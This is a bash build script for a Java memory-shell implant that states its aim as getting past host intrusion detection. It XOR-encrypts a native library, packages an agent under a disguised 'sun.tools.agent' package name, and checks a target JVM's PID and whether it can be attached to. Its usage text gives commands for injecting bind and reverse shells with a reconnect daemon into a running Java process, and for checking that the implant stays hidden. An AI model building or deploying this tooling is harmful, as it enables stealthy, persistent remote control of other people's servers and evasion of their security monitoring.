#!/bin/bash
set -e

echo "=========================================="
echo "  HIDS Bypass MemShell - Universal Build"
echo "  with Environment Check + Reverse Shell"
echo "=========================================="
echo ""

# ============================================
# 颜色定义
# ============================================
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m'

ok()    { echo -e "  ${GREEN}[✓]${NC} $1"; }
fail()  { echo -e "  ${RED}[✗]${NC} $1"; }
warn()  { echo -e "  ${YELLOW}[!]${NC} $1"; }
info()  { echo -e "  ${BLUE}[i]${NC} $1"; }

# ============================================
# JDK 8 检测
# ============================================

detect_jdk8() {
    if [ -n "$JAVA_HOME" ] && [ -f "$JAVA_HOME/include/jni.h" ] && [ -f "$JAVA_HOME/lib/tools.jar" ]; then
        echo "$JAVA_HOME"
        return 0
    fi

    local common_paths=(
        "/usr/lib/jvm/java-1.8.0-openjdk"
        "/usr/lib/jvm/java-8-openjdk-amd64"
        "/usr/lib/jvm/java-8-openjdk"
        "/usr/local/jdk1.8.0_202"
        "/data/java8/jdk1.8.0_202"
        "/opt/jdk1.8.0_202"
        "/opt/jdk8"
    )

    for path in "${common_paths[@]}"; do
        if [ -f "$path/include/jni.h" ] && [ -f "$path/lib/tools.jar" ]; then
            echo "$path"
            return 0
        fi
    done

    local jni_path
    jni_path=$(find / -name "jni.h" -path "*/include/*" 2>/dev/null | head -1)
    if [ -n "$jni_path" ]; then
        local jdk_root
        jdk_root=$(dirname $(dirname "$jni_path"))
        if [ -f "$jdk_root/lib/tools.jar" ]; then
            echo "$jdk_root"
            return 0
        fi
    fi

    return 1
}

download_jdk8() {
    local target="/tmp/jdk8"
    if [ -f "$target/include/jni.h" ] && [ -f "$target/lib/tools.jar" ]; then
        echo "$target"
        return 0
    fi

    echo "  ${YELLOW}[!]${NC} 系统未安装 JDK 8，尝试自动下载..."

    local arch
    arch=$(uname -m)
    local pkg
    case "$arch" in
        x86_64)  pkg="jdk-8u202-linux-x64.tar.gz" ;;
        aarch64) pkg="jdk-8u202-linux-aarch64.tar.gz" ;;
        *) fail "不支持的架构: $arch"; return 1 ;;
    esac

    local mirrors=(
        "https://repo.huaweicloud.com/java/jdk/8u202-b08/$pkg"
        "https://github.com/AdoptOpenJDK/openjdk8-binaries/releases/download/jdk8u202-b08/OpenJDK8U-jdk_x64_linux_hotspot_8u202b08.tar.gz"
    )

    local tmp_tar="/tmp/$pkg"
    local downloaded=false

    for mirror in "${mirrors[@]}"; do
        echo "  尝试: $mirror"
        if curl -sL --connect-timeout 10 -o "$tmp_tar" "$mirror" 2>/dev/null; then
            if [ -s "$tmp_tar" ]; then
                downloaded=true
                break
            fi
        fi
    done

    if [ "$downloaded" != "true" ]; then
        fail "下载失败，请手动安装 JDK 8:"
        echo "    CentOS: yum install -y java-1.8.0-openjdk-devel"
        echo "    Ubuntu: apt install -y openjdk-8-jdk"
        return 1
    fi

    mkdir -p "$target"
    tar xzf "$tmp_tar" -C "$target" --strip-components=1 2>/dev/null
    rm -f "$tmp_tar"

    if [ -f "$target/include/jni.h" ] && [ -f "$target/lib/tools.jar" ]; then
        echo "$target"
        return 0
    else
        fail "解压后验证失败"
        rm -rf "$target"
        return 1
    fi
}

# ============================================
# 环境检查 — 编译阶段
# ============================================

check_build_env() {
    echo "=== 编译环境检查 ==="
    echo ""

    if command -v gcc &>/dev/null; then
        ok "gcc: $(gcc --version | head -1)"
    else
        fail "gcc 未安装"
        echo "    CentOS: yum install -y gcc"
        echo "    Ubuntu: apt install -y gcc"
        return 1
    fi

    if command -v python3 &>/dev/null; then
        ok "python3: $(python3 --version)"
    else
        fail "python3 未安装"
        echo "    CentOS: yum install -y python3"
        echo "    Ubuntu: apt install -y python3"
        return 1
    fi

    if command -v jar &>/dev/null; then
        ok "jar: $(jar --version 2>/dev/null || echo 'found')"
    else
        warn "jar 不在 PATH 中（将从 JDK 路径调用）"
    fi

    echo ""
    return 0
}

# ============================================
# 环境检查 — 目标运行阶段
# ============================================

check_target_env() {
    echo "=== 目标环境检查 ==="
    echo ""

    local target_pid="$1"
    local listen_port="${2:-39051}"

    if [ -z "$target_pid" ]; then
        echo "  当前 Java 进程列表:"
        echo ""
        local jps_bin
        jps_bin=$(which jps 2>/dev/null)
        if [ -n "$jps_bin" ]; then
            $jps_bin -l 2>/dev/null | while read line; do
                local pid_part=$(echo "$line" | awk '{print $1}')
                local name_part=$(echo "$line" | awk '{print $2}')
                local user_part=$(ps -o user= -p "$pid_part" 2>/dev/null)
                echo "    PID: $pid_part  用户: $user_part  应用: $name_part"
            done
        else
            ps aux | grep -E "java|tomcat|spring" | grep -v grep | while read line; do
                local pid_part=$(echo "$line" | awk '{print $2}')
                local user_part=$(echo "$line" | awk '{print $1}')
                local cmd_part=$(echo "$line" | awk '{for(i=11;i<=NF;i++) printf "%s ", $i; print ""}')
                echo "    PID: $pid_part  用户: $user_part  命令: $cmd_part"
            done
        fi
        echo ""
        echo "  用法: bash build.sh --check <PID> [端口]"
        echo "  例:   bash build.sh --check 12345 39051"
        return 0
    fi

    if [ ! -d "/proc/$target_pid" ]; then
        fail "PID $target_pid 不存在"
        return 1
    fi
    ok "PID $target_pid 存在"

    local proc_cmdline
    proc_cmdline=$(cat /proc/$target_pid/cmdline 2>/dev/null | tr '\0' ' ')
    if echo "$proc_cmdline" | grep -q "java\|tomcat\|spring"; then
        ok "是 Java 进程: $(echo "$proc_cmdline" | head -c 80)..."
    else
        fail "PID $target_pid 不是 Java 进程"
        warn "cmdline: $proc_cmdline"
        return 1
    fi

    local proc_user
    proc_user=$(ps -o user= -p "$target_pid" 2>/dev/null)
    local current_user
    current_user=$(whoami)
    if [ "$proc_user" = "$current_user" ]; then
        ok "用户匹配: $proc_user (当前: $current_user)"
    else
        warn "用户不匹配: 目标进程用户=$proc_user, 当前用户=$current_user"
        warn "attach 可能失败，需要切换到 $proc_user 用户执行"
    fi

    local target_java_version=""
    local target_java_home
    target_java_home=$(cat /proc/$target_pid/environ 2>/dev/null | tr '\0' '\n' | grep "^JAVA_HOME=" | cut -d= -f2)
    if [ -n "$target_java_home" ] && [ -x "$target_java_home/bin/java" ]; then
        target_java_version=$($target_java_home/bin/java -version 2>&1 | head -1 | awk -F '"' '{print $2}')
    fi

    if [ -z "$target_java_version" ]; then
        local target_java_bin
        target_java_bin=$(echo "$proc_cmdline" | awk '{print $1}')
        if [ -x "$target_java_bin" ]; then
            target_java_version=$($target_java_bin -version 2>&1 | head -1 | awk -F '"' '{print $2}')
        fi
    fi

    if [ -z "$target_java_version" ]; then
        local jcmd_bin
        jcmd_bin=$(which jcmd 2>/dev/null)
        if [ -n "$jcmd_bin" ]; then
            target_java_version=$($jcmd_bin "$target_pid" VM.version 2>/dev/null | grep "Java HotSpot\|OpenJDK" | head -1)
        fi
    fi

    if [ -n "$target_java_version" ]; then
        ok "目标 JDK 版本: $target_java_version"
        if echo "$target_java_version" | grep -q "1\.8\."; then
            ok "目标 JDK 是 Java 8 — 版本匹配"
        else
            warn "目标 JDK 不是 Java 8 ($target_java_version)"
            warn "Agent 用 Java 8 编译，可能需要降级 target 或用目标 JDK 重新编译"
        fi
    else
        warn "无法检测目标 JDK 版本（不影响注入，但建议确认版本兼容性）"
    fi

    if command -v ss &>/dev/null; then
        if ss -tlnp | grep -q ":$listen_port "; then
            fail "端口 $listen_port 已被占用:"
            ss -tlnp | grep ":$listen_port "
            warn "请使用其他端口: bash build.sh --check <PID> <其他端口>"
            return 1
        else
            ok "端口 $listen_port 可用"
        fi
    elif command -v netstat &>/dev/null; then
        if netstat -tlnp | grep -q ":$listen_port "; then
            fail "端口 $listen_port 已被占用"
            netstat -tlnp | grep ":$listen_port "
            return 1
        else
            ok "端口 $listen_port 可用"
        fi
    else
        warn "无法检查端口占用（缺少 ss 和 netstat）"
    fi

    if [ -r "/proc/$target_pid/maps" ]; then
        ok "/proc/$target_pid 可读"
    else
        warn "/proc/$target_pid/maps 不可读 — 可能影响诊断"
    fi

    if [ -w "/proc/$target_pid" ]; then
        ok "有 attach 权限"
    else
        warn "可能没有 attach 权限（需要 root 或同用户）"
    fi

    local target_cmdline_lower
    target_cmdline_lower=$(echo "$proc_cmdline" | tr 'A-Z' 'a-z')
    if echo "$target_cmdline_lower" | grep -q "javaagent\|agentmain"; then
        warn "目标进程已有 javaagent 参数"
    fi

    if echo "$proc_cmdline" | grep -q "java.security.manager"; then
        warn "目标 JVM 启用了 SecurityManager — agent 可能被限制"
    else
        ok "目标 JVM 未启用 SecurityManager"
    fi

    echo ""
    echo "=== 检查完成 ==="
    echo ""

    return 0
}
# ============================================
# 主流程
# ============================================
# 先解析参数
MODE="build"
TARGET_PID=""
LISTEN_PORT="39051"
if [ "$1" = "--check" ]; then
    MODE="check"
    TARGET_PID="$2"
    LISTEN_PORT="${3:-39051}"
fi
# --check 模式：直接走环境检查，跳过编译
if [ "$MODE" = "check" ]; then
    check_target_env "$TARGET_PID" "$LISTEN_PORT"
    exit 0
fi
# 编译模式：先检查编译环境
if ! check_build_env; then
    exit 1
fi

if [ "$MODE" = "check" ] && [ -z "$TARGET_PID" ]; then
    check_target_env
    exit 0
fi

if [ "$MODE" = "check" ] && [ -n "$TARGET_PID" ]; then
    check_target_env "$TARGET_PID" "$LISTEN_PORT"
    exit 0
fi

echo "=== JDK 8 检测 ==="
JAVA8=$(detect_jdk8)

if [ -z "$JAVA8" ]; then
    JAVA8=$(download_jdk8)
    if [ -z "$JAVA8" ]; then
        exit 1
    fi
fi

ok "JDK 8: $JAVA8"

JAVAC="$JAVA8/bin/javac"
JAVA_BIN="$JAVA8/bin/java"

if [ ! -x "$JAVAC" ]; then
    fail "缺少 javac"
    exit 1
fi

echo ""

WORKDIR=$(dirname "$(readlink -f "$0")")
cd "$WORKDIR"

echo "=== 编译 ==="
echo ""

echo "[1/7] 编译 C 原生库..."
gcc -shared -fPIC -std=c99 -o libbridge.so native_bridge.c \
    -I${JAVA8}/include -I${JAVA8}/include/linux
ok "libbridge.so"

echo "[2/7] 加密原生库..."
mkdir -p resources
python3 -c "
data = open('libbridge.so','rb').read()
key = b'\x4E\x49\x45\x4E\x49'
enc = bytes(b ^ key[i%len(key)] for i,b in enumerate(data))
open('resources/libbridge.enc','wb').write(enc)
print(f'      -> resources/libbridge.enc ({len(enc)} bytes)')
"

echo "[3/7] 创建包目录..."
mkdir -p sun/tools/agent

echo "[4/7] 编译 Agent 类..."
${JAVAC} -cp ${JAVA8}/lib/tools.jar \
    sun/tools/agent/AgentMain.java \
    sun/tools/agent/NativeBridge.java \
    sun/tools/agent/NativeLoader.java
ok "Agent 类编译完成"

echo "[5/7] 编译 Attach 工具..."
${JAVAC} -cp ${JAVA8}/lib/tools.jar Attach.java
ok "Attach 编译完成"

echo "[6/7] 编译测试靶机..."
${JAVAC} DummyApp.java
ok "DummyApp 编译完成"

echo "[7/7] 打包 fat-jar..."
cat > MANIFEST.MF << 'EOF'
Premain-Class: sun.tools.agent.AgentMain
Agent-Class: sun.tools.agent.AgentMain
Can-Redefine-Classes: true
Can-Retransform-Classes: true

EOF
jar cfm agent.jar MANIFEST.MF \
    sun/tools/agent/*.class \
    resources/libbridge.enc
ok "agent.jar 打包完成"

echo ""
echo "=========================================="
echo "  编译完成"
echo "=========================================="
echo ""
echo "  agent.jar: $(pwd)/agent.jar"
echo "  JAVA8:     $JAVA8"
echo ""
echo "--- 使用方式 ---"
echo ""
echo "  1. 环境检查 (列出 Java 进程):"
echo "     bash build.sh --check"
echo ""
echo "  2. 环境检查 (指定目标 PID):"
echo "     bash build.sh --check <PID> [端口]"
echo ""
echo "  3. 启动靶机:"
echo "     $JAVA_BIN DummyApp &"
echo ""
echo "  4. 注入 (仅 bind shell):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar"
echo ""
echo "  5. 注入 (仅反弹 shell):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar reverse.host=<IP>,reverse.port=4444"
echo ""
echo "  6. 注入 (bind + 反弹 + 守护重连):"
echo "     $JAVA_BIN -cp $JAVA8/lib/tools.jar:. Attach <PID> agent.jar port=39051,reverse.host=<IP>,reverse.port=4444,reverse.daemon=1"
echo ""
echo "  7. Bind shell 测试:"
echo "     python3 client.py 127.0.0.1 39051 \"id\""
echo ""
echo "  8. 反弹 shell 监听:"
echo "     python3 listener.py 4444"
echo ""
echo "  9. 验证隐蔽性:"
echo "     ls -la agent.jar"
echo "     ps aux | grep gc"
echo "     ss -tlnp | grep 39051"
echo ""
echo "  10. 清理:"
echo "      kill <PID>; pkill -f gc"
echo ""
